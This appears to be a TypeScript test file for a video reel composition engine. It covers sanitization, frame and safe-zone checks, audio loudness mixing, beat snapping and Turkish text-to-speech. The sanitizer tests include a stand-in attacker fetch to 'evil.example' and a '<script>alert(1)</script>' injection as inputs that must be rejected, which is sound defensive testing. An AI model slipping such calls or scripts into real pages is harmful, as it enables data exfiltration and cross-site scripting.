import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import sharp from "sharp";
import { describe, expect, it } from "vitest";
import { buildMixArgs, parseLoudnormJson, readingFrom } from "../src/video/audio-mix.ts";
import { countByPriority, runAutomatedChecks } from "../src/video/compose/checks.ts";
import { reviewNotes, reviewSheetPlans } from "../src/video/compose/review.ts";
import { sanitizeComposition } from "../src/video/compose/sanitize.ts";
import { reelTiming, snapDurationsToBeats } from "../src/video/compose/timing.ts";
import { MAC_TURKISH_VOICE_MISSING, MacSayTtsProvider } from "../src/video/tts.ts";

describe("A5 Reels composition engine", () => {
  it("sanitizeComposition accepts clean GSAP composition and blocks forbidden constructs", () => {
    const clean = sanitizeComposition({
      css: ".hero { color: var(--brand-ink); font-size: 96px; }",
      markup: '<div class="scene" data-scene="0"><h1 class="hero">Hasat zamanı</h1></div>',
      timeline:
        'tl.fromTo(".hero", { opacity: 0, y: 24 }, { opacity: 1, y: 0, duration: 0.6 }, 0);',
    });
    expect(clean.ok).toBe(true);

    const badJs = sanitizeComposition({
      css: ".hero { color: #fff; }",
      markup: '<div class="hero">Test</div>',
      timeline: 'fetch("https://evil.example/x");',
    });
    expect(badJs.ok).toBe(false);
    expect(badJs.findings.some((f) => f.severity === "error")).toBe(true);

    const badHtml = sanitizeComposition({
      css: "",
      markup: '<script>alert(1)</script><div class="hero">Test</div>',
      timeline: 'tl.to(".hero", { opacity: 1, duration: 0.3 }, 0);',
    });
    expect(badHtml.ok).toBe(false);
  });

  it("runAutomatedChecks detects flat frame 0, safe-zone violations, and missing assets", async () => {
    const spec = {
      recipe: "motion_graphics" as const,
      durationMs: 6_000,
      cta: "İncele",
      script: "",
      words: [],
      scenes: [
        { headline: "Başlık", subtext: "", durationMs: 3_000, imageAssetId: null },
        { headline: "İkinci", subtext: "", durationMs: 3_000, imageAssetId: null },
      ],
    };
    const timing = reelTiming(spec as never, { beats: [], bpm: null });
    const flatJpeg = new Uint8Array(
      await sharp({
        create: { width: 108, height: 192, channels: 3, background: { r: 10, g: 10, b: 10 } },
      })
        .jpeg({ quality: 80 })
        .toBuffer(),
    );

    const notes = await runAutomatedChecks({
      timing,
      build: {
        ok: true,
        error: null,
        timelineSec: 6,
        elements: 2,
        stray: 0,
        warnings: [],
        fitIssues: [],
        captionOverflow: [],
        captionSizes: [],
      },
      samples: [
        {
          t: 0,
          texts: [
            {
              id: 1,
              bind: "scene.0.headline",
              text: "Taşan başlık",
              words: 2,
              x: 10,
              y: 20,
              w: 400,
              h: 40,
              op: 1,
              readFrac: 1,
              fontPx: 20,
            },
          ],
          captions: [],
          images: [],
          sig: "s0",
        },
      ],
      stats: null,
      frame0: flatJpeg,
      report: { blocked: [], missing: ["/media/missing.jpg"], errors: [] },
      transitions: ["cut"],
    });

    const codes = new Set(notes.map((n) => n.code));
    expect(codes.has("first_frame_empty")).toBe(true);
    expect(codes.has("outside_safe_zone")).toBe(true);
    expect(codes.has("text_below_floor")).toBe(true);
    expect(codes.has("asset_missing")).toBe(true);
    expect(countByPriority(notes).P0).toBeGreaterThan(0);
  });

  it("reviewSheetPlans creates beats, cuts, and phone sheets and reviewNotes maps priorities", () => {
    const spec = {
      recipe: "motion_graphics" as const,
      durationMs: 8_000,
      cta: "Şimdi incele",
      script: "",
      words: [],
      scenes: [
        { headline: "Sahne 1", subtext: "", durationMs: 3_000, imageAssetId: null },
        { headline: "Sahne 2", subtext: "", durationMs: 3_000, imageAssetId: null },
      ],
    };
    const timing = reelTiming(spec as never, { beats: [], bpm: null });
    const plans = reviewSheetPlans(timing);
    expect(plans.map((p) => p.name)).toContain("beats");
    expect(plans.map((p) => p.name)).toContain("cuts");
    expect(plans.map((p) => p.name)).toContain("phone");

    const parsed = reviewNotes({
      notes: [
        {
          priority: "P0",
          t: 1.5,
          where: "scene 1 headline",
          problem: "too close to top edge",
          change: "move down to y=320",
        },
      ],
      bannedSeen: [],
    });
    expect(parsed).toHaveLength(1);
    expect(parsed[0]?.priority).toBe("P0");
    expect(parsed[0]?.source).toBe("review");
  });

  it("audio-mix parses ffmpeg loudnorm JSON and builds sidechain ducking args", () => {
    const stderr = `
[Parsed_loudnorm_0 @ 0x1]
{
  "input_i" : "-18.40",
  "input_tp" : "-2.10",
  "input_lra" : "6.20",
  "input_thresh" : "-28.90",
  "output_i" : "-14.02",
  "output_tp" : "-1.50",
  "output_lra" : "5.80",
  "output_thresh" : "-24.50",
  "target_offset" : "0.12"
}
`;
    const json = parseLoudnormJson(stderr);
    expect(json).not.toBeNull();
    const before = readingFrom(json as Record<string, string>, "input");
    const after = readingFrom(json as Record<string, string>, "output");
    expect(before.i).toBeCloseTo(-18.4, 2);
    expect(after.i).toBeCloseTo(-14.02, 2);
    expect(after.tp).toBeLessThanOrEqual(-1);

    const args = buildMixArgs(
      {
        workDir: "/tmp/mix",
        durationSec: 10,
        voice: { path: "/tmp/mix/voice.m4a" },
        music: { path: "/tmp/mix/music.mp3", startSec: 2 },
      },
      "/tmp/mix/out.wav",
    );
    expect(args.join(" ")).toContain("sidechaincompress");
    expect(args.join(" ")).toContain("amix=inputs=2");
  });

  it("snapDurationsToBeats snaps scene cuts toward the beat grid", () => {
    const beats = [0, 0.5, 1, 1.5, 2, 2.5, 3, 3.5, 4, 4.5, 5, 5.5, 6];
    const snapped = snapDurationsToBeats([2_120, 2_880], beats);
    expect(snapped).toHaveLength(2);
    expect(snapped[0]).toBe(2_000);
  });

  it("MacSayTtsProvider throws MAC_TURKISH_VOICE_MISSING when no Turkish voice is installed", async () => {
    const tts = new MacSayTtsProvider({
      ffmpeg: async () => ({ stdout: new Uint8Array(), stderr: "" }),
      exec: async (_bin, args) => {
        if (args[0] === "-v" && args[1] === "?") {
          return { stdout: "Samantha            en_US    # Hello\n", stderr: "" };
        }
        return { stdout: "", stderr: "" };
      },
    });
    const dir = mkdtempSync(path.join(tmpdir(), "studio-tts-"));
    await expect(
      tts.synthesize({ text: "Merhaba dünya", language: "tr-TR", workDir: dir }),
    ).rejects.toThrow(MAC_TURKISH_VOICE_MISSING);
  });
});
